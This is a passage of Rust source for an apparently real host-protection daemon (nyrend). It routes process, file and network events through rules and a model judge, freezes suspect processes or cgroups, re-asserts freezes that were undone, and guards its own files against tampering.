//! Detection loop: enriched events -> prefilter -> judge -> freeze -> uplink.

use std::collections::{HashMap, HashSet, VecDeque};
use std::fs;
use std::os::unix::fs::MetadataExt;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::mpsc::sync_channel;
use std::sync::{Arc, Condvar, Mutex, OnceLock};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

#[path = "fpcheck.rs"]
mod fpcheck;

use crate::containment::{CrateContain, unit_mode};
use crate::profile::{Core, Profile};
use nyren_detect::decide::{self, DEFAULT_MODEL_THRESHOLD, Path as DecisionPath};
use nyren_detect::prefilter::guard::reverse_shell;
use nyren_detect::{
    Candidate, Decision, Event, EventKind, Judge, Kind, Lane, Prefilter, PrefilterConfig, ProcInfo,
};
use nyren_evidence::{Limits, Opened, Registry, STORE_ROOT};
use nyren_proto::{
    Action, AnomalyDetected, Contained, EventBody, FileAccess, FileOp, LaneCounts,
    LicenceStateChanged, NetConn, NyrenEvent, ProcNode, Proto, SignalBatch, Timings, Trace,
    Trigger,
};
use nyren_uplink::{Config, Containment, Counters, EvidenceSource, Target, Uplink, licence};

/// The incident store and its read-only answers, behind the uplink's seam.
struct EvidenceAdapter(Arc<Registry>);

impl EvidenceSource for EvidenceAdapter {
    fn query(&self, incident_id: &str, q: &nyren_proto::Query) -> nyren_proto::Evidence {
        self.0.query(incident_id, q)
    }
    fn close(&self, incident_id: &str) -> Result<String, String> {
        self.0.close(incident_id)
    }
}

pub struct Options {
    pub control_plane: Option<String>,
    pub print: bool,
    pub dry_run: bool,
    /// The model's verdict threshold; defaults to the model's own.
    pub threshold: Option<f64>,
    pub model: Option<PathBuf>,
    pub profile: Profile,
    /// Pause each candidate until the model decides (off: candidates run meanwhile).
    pub hold: Option<Duration>,
    /// Sent with the licence request; never logged.
    pub licence_key: Option<String>,
    /// `--no-licence-gate` not given; the profile can still turn it off.
    pub licence_gate: bool,
    /// `--decision-mode`; unset: the profile's, else rules-then-model.
    pub decision_mode: Option<decide::Mode>,
}

pub struct Pipeline {
    opts: Options,
    prefilter: Prefilter,
    /// Queue to the model thread; `None`: no model, candidates keep their rule's score.
    judge: Option<Arc<JudgeQueue>>,
    threshold: f64,
    shared: Arc<Out>,
    counts: LaneCounts,
    /// Reported in every heartbeat.
    counters: Arc<Counters>,
    max_score: f64,
    bpf_seen: HashMap<u32, u64>,
    /// Per pid: its system.slice unit for the trust checks (core/expected), resolved from the
    /// cgroup path, not the process label. Cleared every tick, as pids are reused.
    unit_cache: HashMap<u32, Option<String>>,
    /// Per unit: its FragmentPath. Cleared every tick.
    fragment_cache: HashMap<String, Option<String>>,
}

/// Kill switch: while it exists the LSM denials are off and writes to nyren's own files are
/// allowed (the installer's path); its appearance is reported instead.
pub(crate) const DISABLE_ENFORCE: &str = "/run/nyren/disable-enforce";

/// nyren's own files: the config, licence, profile and rules, the binary, the model and state,
/// its units, and the boot setting that keeps the bpf LSM on.
const OWN_PATHS: &[&str] = &[
    "/etc/nyren/",
    "/usr/local/bin/nyrend",
    "/var/lib/nyren/",
    "/etc/systemd/system/nyrend.service",
    "/etc/systemd/system/nyren.slice",
    "/etc/default/grub.d/",
];

/// Writes to nyren's own files, or ptrace of nyrend, by anyone but nyrend while the kill
/// switch is not set. Who writes (comm, parent) is not trusted: root can name a process anything.
fn tamper(ev: &Event) -> bool {
    let hit = match &ev.kind {
        EventKind::Ptrace { target_pid } => *target_pid == std::process::id(),
        EventKind::Open { path, write: true } => OWN_PATHS.iter().any(|p| path.starts_with(p)),
        _ => false,
    };
    hit && !Path::new(DISABLE_ENFORCE).exists()
}

/// A process nyrend itself spawned (systemctl for stop_unit, the incident hook, systemctl
/// show): the kernel reports nyrend as its parent. Anything else in nyrend's unit is not.
fn own_child(p: &ProcInfo) -> bool {
    p.ppid == std::process::id()
}

fn tamper_rule() -> crate::profile::Rule {
    crate::profile::Rule {
        name: decide::TAMPER.into(),
        event: None,
        path_prefix: Vec::new(),
        parent: Vec::new(),
        unit: None,
        kind: "kernel_tamper".into(),
        action: "freeze".into(),
        thawable: false,
        validate: false,
    }
}

/// Which identity a gated pre-verdict release matches (see [`Out::resume_gated`]).
enum Who {
    /// A verdict for a specific candidate: release only a hold with this exact start.
    Verdict(Option<u64>),
    /// Expiry/shutdown: release the pid's hold by its own identity.
    SelfId,
}

fn alive(pid: u32) -> bool {
    // A liveness read (no signal): the kernel keeps /proc/<pid> while the task exists (a zombie
    // included — callers pair this with `zombie`). Kept a read so the one owner module holds
    // every actual signal.
    std::path::Path::new("/proc").join(pid.to_string()).exists()
}

/// Units and cgroups never paused (nyrend itself, Boat's agent, ssh, tailscale, systemd).
fn protected(pid: u32) -> bool {
    let Ok(cg) = fs::read_to_string(format!("/proc/{pid}/cgroup")) else {
        return true;
    };
    let path = cg.lines().find_map(|l| l.strip_prefix("0::")).unwrap_or("");
    for part in path.split('/') {
        let name = part.strip_prefix("system-").unwrap_or(part);
        if name == "init.scope"
            || [
                "nyren",
                "ascii-agent",
                "systemd",
                "ssh",
                "dbus",
                "tailscale",
            ]
            .iter()
            .any(|p| name.starts_with(p))
        {
            return true;
        }
        if part.ends_with(".service") || part.ends_with(".scope") {
            break;
        }
    }
    false
}

fn target_of(cgroup_root: &Path, c: &Candidate) -> Target {
    let comm = Some(c.target.comm.clone())
        .filter(|c| !c.is_empty())
        .or_else(|| live(c.target.pid, "").and_then(|t| t.comm));
    Target {
        pid: Some(c.target.pid as i32),
        comm,
        // The containment target is the recorded unit's name ONLY when it is a genuine /system.slice/
        // unit: `unit_mode` validates a name against /system.slice/ alone, so a nyren.slice /
        // init.scope / custom-slice / container unit (system_unit_name == None) must fall through to
        // a pid-only hold — otherwise its bare name could collide with a real system.slice unit and
        // freeze that one via the pid-less exited-target path. `contain` re-checks live membership.
        unit: c
            .target
            .system_unit
            .as_deref()
            .and_then(nyren_common::system_unit_name)
            .filter(|u| unit_mode(cgroup_root, u))
            .map(str::to_owned),
        start: c.target.start,
    }
}

/// What is left to contain when the candidate exited: its system unit, else its parent.
fn rest_of_tree(cgroup_root: &Path, c: &Candidate) -> (Target, String) {
    if let Some(unit) = c
        .target
        .system_unit
        .as_deref()
        .and_then(nyren_common::system_unit_name)
        .filter(|u| unit_mode(cgroup_root, u))
    {
        let what = format!("unit {unit}");
        return (
            Target {
                unit: Some(unit.to_owned()),
                ..Target::default()
            },
            what,
        );
    }
    // The nearest ancestor that is a real process, not PID 1 / kernel: freezing systemd (pid 1)
    // is never the containment, and `contain` would refuse it, opening a spurious incident.
    let parent = c
        .window
        .events
        .iter()
        .rev()
        .find(|e| e.proc.pid == c.target.pid)
        .and_then(|e| e.proc.ancestry.iter().find(|(pid, _)| *pid > 1).cloned());
    match parent {
        Some((pid, comm)) => match live(pid, &comm) {
            Some(t) => {
                let what = format!(
                    "parent pid {pid} ({})",
                    t.comm.as_deref().unwrap_or_default()
                );
                (t, what)
            }
            None => (
                Target::default(),
                format!("nothing (parent pid {pid} is gone)"),
            ),
        },
        None => (Target::default(), "nothing (no parent known)".into()),
    }
}

/// A pid-only target for a running process, its comm and start time read now; `known` is
/// the comm seen when flagged, kept if /proc has none. `None` when the process is gone.
fn live(pid: u32, known: &str) -> Option<Target> {
    let start = crate::enrich::proc_start(pid)?;
    let comm = fs::read_to_string(format!("/proc/{pid}/comm"))
        .map(|s| s.trim().to_owned())
        .ok()
        .filter(|c| !c.is_empty())
        .unwrap_or_else(|| known.to_owned());
    Some(Target {
        pid: Some(pid as i32),
        comm: Some(comm),
        unit: None,
        start: Some(start),
    })
}

/// bpf() calls by one process within this span reach detection once.
const BPF_COLLAPSE_NS: u64 = 5_000_000_000;

/// What escalation tasks share.
struct Out {
    vm_id: String,
    vm_short: String,
    run: String,
    seq: Mutex<(u64, u64)>,
    uplink: Option<Uplink>,
    contain: Arc<Mutex<CrateContain>>,
    print: bool,
    dry_run: bool,
    /// What may freeze; in advisory mode a model verdict is reported only.
    mode: decide::Mode,
    /// Pids already escalated.
    frozen: Mutex<HashSet<u32>>,
    /// Process trees (window roots) with a candidate before the model or an open incident.
    trees: Mutex<HashMap<String, Tree>>,
    /// Pre-verdict holds, behind their OWN lock (the owner `contain::Preverdict`), independent of
    /// `contain` so a candidate is stopped promptly even while a verdict's systemctl call holds
    /// the executor lock. Lock order is ALWAYS `contain` then `preverdict`, never the reverse.
    preverdict: Mutex<contain::Preverdict>,
    /// Per candidate pid: when each stage happened (monotonic ns), for `timings`.
    stamps: Mutex<HashMap<u32, Stamps>>,
    /// Candidate pids in a core system unit, with that unit.
    core: Mutex<HashMap<u32, String>>,
    /// Where unit cgroups live, to see whether an incident's unit is still frozen.
    cgroup_root: PathBuf,
    /// Tests: every event sent, in order.
    sink: Option<Mutex<Vec<NyrenEvent>>>,
    /// Open incidents' trace stores and the fix agent's read-only answers.
    evidence: Arc<Registry>,
    hold: Option<Duration>,
    /// The false-positive check of model-path freezes; `None`: off, no gateway, or dry-run.
    fp: Option<fpcheck::FpCfg>,
    /// Tamper events this run (the heartbeat's `protection.tamper`).
    tamper: AtomicU64,
    /// Freezes found undone this run (`protection.undone`).
    undone: AtomicU64,
}

/// One incident per process tree: later candidates in it are attached, not new incidents.
enum Tree {
    /// A candidate is with the model; these arrived meanwhile.
    Pending(Vec<Candidate>),
    /// A guard or rule is freezing it; these arrived meanwhile and attach to its incident.
    Freezing(Vec<Candidate>),
    Open(Incident),
}

struct Incident {
    id: String,
    /// What the incident froze, to see whether it still is.
    held: Held,
    /// Dry-run: its target pid, and when it opened or last took a candidate.
    pid: Option<u32>,
    last: std::cell::Cell<std::time::Instant>,
    /// Reported on the model's verdict and not frozen (advisory): bounded like dry-run.
    advisory: bool,
    /// A unit freeze: the processes in its cgroup (and below) at the freeze, the target included.
    members: Vec<u32>,
    /// Found undone on the last tick; acted on when it still is on the next one, so a thaw
    /// the control plane ordered (in flight while we look) is never taken for tamper.
    undone_seen: std::cell::Cell<bool>,
}

/// Dry-run freezes nothing: an incident takes later candidates while its target lives or
/// for this long after its last one.
const DRY_RUN_WINDOW: Duration = Duration::from_secs(60);

enum Held {
    /// A unit's cgroup directory and its inode at the freeze: a unit stopped or restarted
    /// gets a new (or no) cgroup.
    Unit(PathBuf, u64),
    /// One or more SIGSTOP'd pids, each with its start time when known (a reused pid is
    /// another process). `[0]` is the original target; later entries are siblings absorbed
    /// into this incident while it was open (pid-only mode, where no cgroup covers them).
    Pid(Vec<(u32, Option<u64>)>),
    Nothing,
}

impl Incident {
    fn new(id: &str, target: &Target, frozen: bool, cgroup_root: &Path) -> Self {
        // The containment target carries the resolved freeze unit.
        let unit = target.unit.as_deref().filter(|u| unit_mode(cgroup_root, u));
        let held = match (frozen, unit, target.pid) {
            (false, ..) => Held::Nothing,
            (true, Some(u), _) => {
                let dir = cgroup_root.join("system.slice").join(u);
                match fs::metadata(&dir) {
                    Ok(m) => Held::Unit(dir, m.ino()),
                    Err(_) => Held::Nothing,
                }
            }
            (true, None, Some(pid)) if pid > 0 => Held::Pid(vec![(pid as u32, target.start)]),
            _ => Held::Nothing,
        };
        let pid = target.pid.filter(|p| *p > 0).map(|p| p as u32);
        let mut members = match &held {
            Held::Unit(dir, _) => procs_under(dir),
            _ => Vec::new(),
        };
        members.extend(pid);
        members.sort_unstable();
        members.dedup();
        Incident {
            id: id.to_owned(),
            held,
            members,
            pid,
            last: std::cell::Cell::new(std::time::Instant::now()),
            advisory: false,
            undone_seen: std::cell::Cell::new(false),
        }
    }

    /// Dry-run: its target pid is alive, or it took a candidate within the window.
    fn recent(&self) -> bool {
        self.pid.is_some_and(alive) || self.last.get().elapsed() < DRY_RUN_WINDOW
    }

    /// This incident holds its processes by pid (SIGSTOP), not through a unit's cgroup: a
    /// later related process is not covered by any freeze, so it must be held on its own pid.
    fn pid_hold(&self) -> bool {
        matches!(self.held, Held::Pid(_))
    }

    /// The candidate `(pid, start)` is already one of this incident's held pids — the SAME
    /// process, not just the same pid number. A pid reused since (different start) is NOT held,
    /// so it is adopted fresh rather than skipped.
    fn held_pid(&self, pid: u32, start: Option<u64>) -> bool {
        matches!(&self.held, Held::Pid(pids)
            if pids.iter().any(|(p, s)| *p == pid && *s == start && same_process(pid, *s)))
    }

    /// Live held pids: the primary and absorbed siblings whose process is still present.
    fn live_held(&self) -> usize {
        match &self.held {
            Held::Pid(pids) => pids
                .iter()
                .filter(|(p, s)| same_process(*p, *s) && alive(*p))
                .count(),
            _ => 0,
        }
    }

    /// Records a sibling absorbed into a pid-only incident, so this incident's tamper re-assert
    /// covers its pid too (the executor already holds it under the same id). Exited or recycled
    /// entries are dropped first, so the list stays bounded by the live count and a reused pid
    /// cannot linger as a stale "held" entry.
    fn absorb_pid(&mut self, pid: u32, start: Option<u64>) {
        if let Held::Pid(pids) = &mut self.held {
            pids.retain(|(p, s)| same_process(*p, *s) && alive(*p));
            if !pids.iter().any(|(p, _)| *p == pid) {
                pids.push((pid, start));
            }
        }
        if !self.members.contains(&pid) {
            self.members.push(pid);
        }
    }

    /// Something of it is still frozen: the same unit instance with its cgroup frozen, or
    /// the stopped pid.
    fn frozen(&self) -> bool {
        match &self.held {
            Held::Unit(dir, ino) => {
                fs::metadata(dir).is_ok_and(|m| m.ino() == *ino)
                    && fs::read_to_string(dir.join("cgroup.freeze")).is_ok_and(|f| f.trim() == "1")
            }
            // Still frozen while ANY held pid (the target or an absorbed sibling) is stopped.
            Held::Pid(pids) => pids.iter().any(|(pid, start)| {
                same_process(*pid, *start)
                    && fs::read_to_string(format!("/proc/{pid}/stat")).is_ok_and(|s| {
                        s.rsplit_once(") ")
                            .is_some_and(|(_, rest)| rest.starts_with('T') || rest.starts_with('t'))
                    })
            }),
            Held::Nothing => false,
        }
    }

    /// The unit instance it froze is gone (stopped or killed): what still arrives from it
    /// belongs to this incident.
    fn ended(&self) -> bool {
        matches!(&self.held, Held::Unit(dir, _) if !dir.exists())
    }
    /// How someone else undid this incident's freeze, if they did.
    fn undone(&self) -> Option<Undone> {
        match &self.held {
            Held::Unit(dir, ino) => {
                if !fs::metadata(dir).is_ok_and(|m| m.ino() == *ino) {
                    return None;
                }
                if fs::read_to_string(dir.join("cgroup.freeze")).is_ok_and(|f| f.trim() == "0") {
                    return Some(Undone::Thawed(dir.clone()));
                }
                let root = dir.ancestors().nth(2)?;
                self.members.iter().copied().find_map(|pid| {
                    if !alive(pid) || zombie(pid) {
                        return None;
                    }
                    let cg = fs::read_to_string(format!("/proc/{pid}/cgroup")).ok()?;
                    let now = root.join(
                        cg.lines()
                            .find_map(|l| l.strip_prefix("0::"))?
                            .trim_start_matches('/'),
                    );
                    (!now.starts_with(dir)).then(|| Undone::MovedOut(dir.clone(), pid))
                })
            }
            // The first held pid (target or absorbed sibling) that is the same process but
            // running again: someone resumed our SIGSTOP. One per tick; the next catches the rest.
            Held::Pid(pids) => pids.iter().find_map(|(pid, start)| {
                if !same_process(*pid, *start) {
                    return None;
                }
                let state = proc_state(*pid)?;
                (!matches!(state, 'T' | 't' | 'Z' | 'X')).then_some(Undone::Resumed(*pid))
            }),
            Held::Nothing => None,
        }
    }
}

/// A freeze someone else undid.
#[derive(Debug, PartialEq)]
enum Undone {
    /// The unit's `cgroup.freeze` was written back to 0.
    Thawed(PathBuf),
    /// The target was moved out of its frozen unit's cgroup.
    MovedOut(PathBuf, u32),
    /// The stopped pid runs again.
    Resumed(u32),
}

impl Undone {
    fn describe(&self) -> String {
        match self {
            Undone::Thawed(d) => format!("cgroup.freeze of {} written back to 0", d.display()),
            Undone::MovedOut(d, pid) => format!("pid {pid} moved out of {}", d.display()),
            Undone::Resumed(pid) => format!("stopped pid {pid} resumed"),
        }
    }

    /// Re-asserts through the contain owner, which re-freezes/re-stops ONLY while the executor
    /// still holds `incident` (checked under the executor lock, atomic with the write/signal), so
    /// a control-plane Thaw in the reconcile gap is never undone. `Ok(false)` = no longer held.
    fn redo(&self, c: &CrateContain, incident: &str) -> std::io::Result<bool> {
        match self {
            Undone::Thawed(d) => c.reassert_freeze(incident, d),
            Undone::MovedOut(d, pid) => c.reassert_move(incident, d, *pid as i32),
            Undone::Resumed(pid) => c.reassert_stop(incident, *pid as i32),
        }
    }
}

/// Every pid in the cgroup `dir` and its descendants.
fn procs_under(dir: &Path) -> Vec<u32> {
    let mut pids: Vec<u32> = fs::read_to_string(dir.join("cgroup.procs"))
        .map(|s| s.lines().filter_map(|l| l.trim().parse().ok()).collect())
        .unwrap_or_default();
    if let Ok(entries) = fs::read_dir(dir) {
        for e in entries.flatten() {
            if e.file_type().is_ok_and(|t| t.is_dir()) {
                pids.extend(procs_under(&e.path()));
            }
        }
    }
    pids
}

/// `pid` still holds the process that started at `start`, if that is known.
fn same_process(pid: u32, start: Option<u64>) -> bool {
    start.is_none_or(|s| crate::enrich::proc_start(pid) == Some(s))
}

fn proc_state(pid: u32) -> Option<char> {
    let stat = fs::read_to_string(format!("/proc/{pid}/stat")).ok()?;
    stat.rsplit_once(") ")?.1.chars().next()
}

fn zombie(pid: u32) -> bool {
    proc_state(pid).is_none_or(|s| s == 'Z' || s == 'X')
}

impl Pipeline {
    /// Needs a tokio runtime when a control plane is set.
    pub fn new(opts: Options) -> Self {
        // Take back the holds a previous run persisted, so a restart (upgrade, crash,
        // `systemctl restart`) never orphans a stopped process or a frozen unit. Adopt-only and
        // signal-free; the report drives the re-announce and the dropped/corrupt reporting below.
        let (contain, reconcile) = CrateContain::restore(
            opts.profile.incident_hook.clone(),
            PathBuf::from("/var/lib/nyren/held.state"),
        );
        let contain = Arc::new(Mutex::new(contain));
        let evidence = Arc::new(Registry::new(
            &opts.profile.evidence,
            STORE_ROOT,
            Limits::default(),
        ));
        eprintln!(
            "nyrend: evidence access {}",
            if evidence.enabled() {
                "incident"
            } else {
                "off"
            }
        );
        let uplink = opts.control_plane.as_ref().map(|g| {
            let mut cfg = Config::new(g.clone());
            cfg.evidence = Some(Arc::new(EvidenceAdapter(evidence.clone())));
            cfg.licence_key = opts.licence_key.clone();
            cfg.status_path = Some(nyren_uplink::STATUS_PATH.into());
            if opts.licence_gate && opts.profile.licence_gate {
                let timing = licence::Timing::from_env();
                cfg.licence_every = timing.every;
                let gate = licence::Gate::load(
                    Some(Path::new(licence::STATE_PATH)),
                    timing,
                    licence::unix_now(),
                );
                eprintln!(
                    "nyrend: licence gate on, state {}",
                    nyren_uplink::state_name(gate.state())
                );
                cfg.licence_gate = Some(gate);
            } else {
                eprintln!("nyrend: licence gate off");
            }
            Uplink::start(cfg, contain.clone())
        });
        if let Some(u) = &uplink {
            u.set_enforcing(!opts.dry_run);
        }
        let vm_id = match &uplink {
            Some(u) => u.vm_id().to_owned(),
            None => fs::read_to_string("/etc/machine-id")
                .map(|s| s.trim().to_owned())
                .unwrap_or_else(|_| "unknown-vm".into()),
        };
        let shared = Arc::new(Out {
            vm_short: vm_id.chars().take(8).collect(),
            vm_id,
            run: run_id(),
            seq: Mutex::new((0, 0)),
            uplink,
            contain,
            print: opts.print,
            dry_run: opts.dry_run,
            mode: opts
                .decision_mode
                .or(opts.profile.decision_mode)
                .unwrap_or_default(),
            frozen: Mutex::new(HashSet::new()),
            trees: Mutex::new(HashMap::new()),
            preverdict: Mutex::new(contain::Preverdict::new(
                contain::Config::default().proc_root,
            )),
            stamps: Mutex::new(HashMap::new()),
            hold: opts.hold.filter(|_| !opts.dry_run),
            core: Mutex::new(HashMap::new()),
            cgroup_root: "/sys/fs/cgroup".into(),
            sink: None,
            fp: (opts.control_plane.is_some()
                && !opts.dry_run
                && opts.profile.fp_check.mode == nyren_detect::fpcheck::Mode::On)
                .then(|| fpcheck::FpCfg::new(&opts.profile)),
            evidence,
            tamper: AtomicU64::new(0),
            undone: AtomicU64::new(0),
        });
        let mode = shared.mode;
        let judge = match (&opts.model, mode.uses_model()) {
            (Some(m), true) => {
                let j = spawn_judge(
                    m.clone(),
                    opts.threshold,
                    shared.clone(),
                    opts.profile.clone(),
                    opts.print,
                );
                if j.is_none() {
                    eprintln!(
                        "nyrend: ERROR: model {} did not load; decision mode {} is degraded to rules and guards only",
                        m.display(),
                        mode.as_str()
                    );
                }
                j
            }
            (None, true) => {
                eprintln!(
                    "nyrend: ERROR: no model set (--model, NYREN_MODEL); decision mode {} is degraded to rules and guards only",
                    mode.as_str()
                );
                None
            }
            (_, false) => None,
        };
        let threshold = match &judge {
            Some((_, t)) => *t,
            None => opts.threshold.unwrap_or(DEFAULT_MODEL_THRESHOLD),
        };
        eprintln!("nyrend: decision mode {}", mode.as_str());
        match &judge {
            Some(_) => eprintln!("nyrend: judge model (own thread) threshold {threshold}"),
            None => eprintln!("nyrend: judge none: only rules and guards freeze"),
        }
        let judge = judge.map(|(tx, _)| tx);
        // Take the re-adopted holds into the live bookkeeping (mark them held for verdicts +
        // self-protection, rebuild their incidents) and re-announce them; report what was
        // dropped or moved aside.
        shared.reconcile_startup(reconcile);
        let counters = shared
            .uplink
            .as_ref()
            .map(Uplink::counters)
            .unwrap_or_default();
        Pipeline {
            opts,
            prefilter: Prefilter::new(PrefilterConfig::default()),
            judge,
            threshold,
            shared,
            counts: LaneCounts::default(),
            counters,
            max_score: 0.0,
            bpf_seen: HashMap::new(),
            unit_cache: HashMap::new(),
            fragment_cache: HashMap::new(),
        }
    }

    pub fn push(&mut self, ev: Event) {
        self.counters.events_watched.fetch_add(1, Ordering::Relaxed);
        match ev.kind.lane() {
            Lane::Process => self.counts.process += 1,
            Lane::File => self.counts.file += 1,
            Lane::Network => self.counts.network += 1,
            Lane::Memory => self.counts.memory += 1,
        }
        if self.opts.print {
            print_event(&ev);
        }
        if ev.proc.pid == std::process::id() || own_child(&ev.proc) || self.passive() {
            return;
        }
        self.shared.evidence.record(&ev);
        if let EventKind::Bpf { .. } = ev.kind {
            let last = self.bpf_seen.insert(ev.proc.pid, ev.ts);
            if last.is_some_and(|t| ev.ts.saturating_sub(t) < BPF_COLLAPSE_NS) {
                return;
            }
        }
        let (is_tamper, custom) = if tamper(&ev) {
            self.shared.tamper.fetch_add(1, Ordering::Relaxed);
            (true, Some(tamper_rule()))
        } else {
            (false, self.opts.profile.rule_for(&ev).cloned())
        };
        let event_mono = wall_to_kernel(ev.ts);
        let proc = ev.proc.clone();
        let lane = ev.kind.lane();
        let what = decide::describe_event(&ev);
        let shell = reverse_shell(&ev);
        let found = self.prefilter.push(ev);
        let custom = custom.or_else(|| {
            found
                .as_ref()
                .and_then(|c| self.opts.profile.pack_rule(&c.window))
        });
        let prefilter = &self.prefilter;
        let shell_seen = shell.is_some();
        let Some((mut c, mut guard)) =
            decide::candidate(found, custom.as_ref(), shell, &proc, lane, &what, || {
                prefilter.window_of(&proc)
            })
        else {
            return;
        };
        self.counters
            .candidates_scanned
            .fetch_add(1, Ordering::Relaxed);
        // The tamper rule is a guard, not one of the owner's rules.
        let mut custom_rule = custom.filter(|_| !is_tamper);
        let fingerprint = custom_rule.as_ref().and_then(|r| {
            c.window
                .events
                .iter()
                .rev()
                .find(|e| e.proc.pid == proc.pid)
                .map(|e| nyren_detect::fpcheck::fingerprint(&r.name, e))
        });
        // The exact thing a rule froze and the check thawed as a false positive: the model judges it.
        if !shell_seen
            && let (Some(fp), Some(r)) = (&fingerprint, &custom_rule)
            && self
                .shared
                .fp
                .as_ref()
                .is_some_and(|cfg| fpcheck::recurs(cfg, fp))
        {
            eprintln!(
                "nyrend: rule {} recurrence after a validated false positive: to the model",
                r.name
            );
            custom_rule = None;
            guard = false;
        }
        let thawable = decide::thawable(&c, custom_rule.as_ref());
        let path = decide::decide(
            &c,
            custom_rule.as_ref(),
            guard,
            &self.opts.profile,
            // Recorded system units survive process exit. Cache live lookups for missing hints.
            |pid, hint| {
                hint.map(str::to_owned).or_else(|| {
                    self.unit_cache
                        .entry(pid)
                        .or_insert_with(|| unit(pid))
                        .clone()
                })
            },
            |u| {
                self.fragment_cache
                    .entry(u.to_owned())
                    .or_insert_with(|| fragment(u))
                    .clone()
            },
            self.threshold,
            None,
            self.shared.mode,
        );
        // In model-only a profile or pack rule goes to the model like any other candidate.
        let guard = guard && path.freezes();
        if let DecisionPath::Expected { unit } = path {
            if self.opts.print {
                println!("expected rule={} pid={} unit={unit}", c.rule, c.target.pid);
            }
            return;
        }
        self.shared.stamps.lock().unwrap().insert(
            c.target.pid,
            Stamps {
                event: event_mono,
                picked: mono_ns(),
                ..Stamps::default()
            },
        );
        self.max_score = self.max_score.max(c.score);
        if !guard && let Some(p) = c.window.events.last().map(|e| e.proc.clone()) {
            let units = self.units_of(&p);
            let cache = &mut self.fragment_cache;
            match self
                .opts
                .profile
                .core_unit(units.iter().map(String::as_str), |u| {
                    cache
                        .entry(u.to_owned())
                        .or_insert_with(|| fragment(u))
                        .clone()
                }) {
                Core::Unit(unit) => {
                    self.shared.core.lock().unwrap().insert(c.target.pid, unit);
                }
                Core::Unpackaged(why) => c.reason = format!("{}; {why}", c.reason),
                Core::No => {}
            }
        }
        match path {
            DecisionPath::Guard | DecisionPath::Rule => {}
            DecisionPath::Unjudged { .. } => {
                if let Some(q) = &self.judge {
                    self.shared.hold(&c);
                    if let Some(c) = self.shared.enter(c) {
                        self.shared
                            .stamp(c.target.pid, |t| t.queued = Some(mono_ns()));
                        q.push(Job { c, guard: None });
                    }
                } else if self.opts.print {
                    println!("unjudged rule={} prior={:.2}", c.rule, c.score);
                }
                return;
            }
            DecisionPath::Expected { .. }
            | DecisionPath::CoreUnit { .. }
            | DecisionPath::Model { .. }
            | DecisionPath::Advisory { .. } => unreachable!(),
        }
        // An advisory incident (reported on the model's word, nothing frozen) never absorbs a
        // guard or rule: those freeze as their own incident.
        if !self.shared.advisory(&c.window.root) && self.shared.attach(&c) {
            return;
        }
        if self.shared.gone(&c) {
            return;
        }
        if self.opts.print {
            println!("guard rule={} prior={:.2}", c.rule, c.score);
        }
        if !self.shared.claim(c.target.pid) {
            return;
        }
        self.shared.freezing(&c.window.root);
        if c.decision == Decision::Ambiguous {
            c.kind = Kind::Anomaly;
        }
        let out = self.shared.clone();
        let q = self.judge.clone();
        let rule = matches!(path, DecisionPath::Rule)
            .then(|| custom_rule.clone())
            .flatten();
        tokio::spawn(async move {
            let (target, what) = if alive(c.target.pid) {
                (target_of(&out.cgroup_root, &c), describe(&c))
            } else {
                rest_of_tree(&out.cgroup_root, &c)
            };
            let (inc, frozen, actions) = out.contain_target(&c, target.clone(), what).await;
            let timings = out.timings(c.target.pid, "guard", Some(&c.rule));
            out.anomaly(
                &c,
                &inc,
                frozen,
                &actions,
                &format!("rule:{}", c.rule),
                (timings.clone(), thawable),
            );
            // A host owner's rule froze it: validated by the same check before it escalates.
            if frozen && let Some(rule) = rule {
                let frozen_ns = out
                    .stamps
                    .lock()
                    .unwrap()
                    .get(&c.target.pid)
                    .and_then(|t| t.frozen)
                    .unwrap_or_else(mono_ns);
                fpcheck::start(
                    &out,
                    &tokio::runtime::Handle::current(),
                    fpcheck::Frozen {
                        path: "rule",
                        rule: Some(rule),
                        inc: inc.clone(),
                        c: c.clone(),
                        model: String::new(),
                        score: c.score,
                        threshold: 0.0,
                        prior: c.score,
                        thawable,
                        frozen_ns,
                        fingerprint,
                    },
                );
            }
            out.open(&c.window.root, &inc, &target, frozen);
            match q {
                Some(q) => q.push({
                    out.stamp(c.target.pid, |t| t.queued = Some(mono_ns()));
                    Job {
                        c,
                        guard: Some(Guarded {
                            inc,
                            frozen,
                            actions,
                            thawable,
                        }),
                    }
                }),
                None if frozen => out.contained(&c, &inc, actions, timings, thawable),
                None => {}
            }
        });
    }

    /// System units for the core-unit check, preferring the process's recorded system unit. The
    /// recorded value is top-slice-qualified, so the bare `system.slice/` name is recovered for the
    /// name-based core check; a non-`system.slice` recorded unit yields no trust name (only a live
    /// `/proc` read of an ancestor, itself a bare `system.slice` name, can).
    fn units_of(&mut self, p: &ProcInfo) -> Vec<String> {
        std::iter::once((
            p.pid,
            p.system_unit
                .as_deref()
                .and_then(nyren_common::system_unit_name),
        ))
        .chain(p.ancestry.iter().map(|(pid, _)| (*pid, None)))
        .filter_map(|(pid, hint)| {
            hint.map(str::to_owned).or_else(|| {
                self.unit_cache
                    .entry(pid)
                    .or_insert_with(|| unit(pid))
                    .clone()
            })
        })
        .collect()
    }

    /// Reported upward in every heartbeat.
    pub fn set_sensors(&self, sensors: nyren_proto::Sensors) {
        if let Some(u) = &self.shared.uplink {
            u.set_sensors(sensors);
        }
    }

    /// Confirmed unlicensed: nothing is judged, held or frozen. Already frozen stays frozen.
    pub fn passive(&self) -> bool {
        self.shared.uplink.as_ref().is_some_and(Uplink::passive)
    }

    /// Once a second: re-asserts undone freezes and reports the kill switch appearing while
    /// `enforcing`. Returns the tamper and undone counts of this run.
    pub fn guard(&self, kill_switch: bool, appeared: bool, enforcing: bool) -> (u64, u64) {
        if appeared && enforcing {
            self.shared.kill_switch_set();
        }
        self.shared.reassert(kill_switch);
        (
            self.shared.tamper.load(Ordering::Relaxed),
            self.shared.undone.load(Ordering::Relaxed),
        )
    }

    /// What the heartbeat reports as self-protection.
    pub fn set_protection(&self, p: nyren_proto::Protection) {
        if let Some(u) = &self.shared.uplink {
            u.set_protection(p);
        }
    }

    /// The last heartbeat, marked `stopping`, before nyrend exits on request.
    pub async fn goodbye(&self) {
        // Resume every pre-verdict hold no incident owns, so a restart never leaves a candidate
        // that was mid-judgement SIGSTOP'd with no record for the next daemon. Count only the ones
        // actually resumed ("released unjudged at shutdown"), so a restart can never be a silent
        // way past judgement. Executor gate first, then the pre-verdict release (the one order).
        let pids = self.shared.preverdict.lock().unwrap().pids();
        let mut released = 0usize;
        for pid in pids {
            // Blocking (shutdown path) is fine; resume_gated is the one place both locks are taken.
